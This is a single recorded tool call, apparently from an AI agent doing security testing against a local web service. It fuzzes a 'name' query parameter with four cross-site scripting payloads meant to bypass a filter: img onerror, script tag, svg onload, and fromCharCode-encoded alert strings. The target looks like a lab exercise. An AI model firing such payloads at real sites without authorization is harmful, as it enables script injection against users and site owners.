# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":2048,"max-requests":10,"query":{"name":"{{params(p)}}"},"url":"http://127.0.0.1:32960/page","variables":{"p":["\u003cimg src=x onerror=alert(\u0026#39;XSS\u0026#39;)\u003e","\u003cSCRIPT\u003ealert(\"XSS\")\u003c/SCRIPT\u003e","\u003csvg onload=alert(/XSS/)\u003e","\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e"]}},"identifier":"batch_filter_bypass"}
```

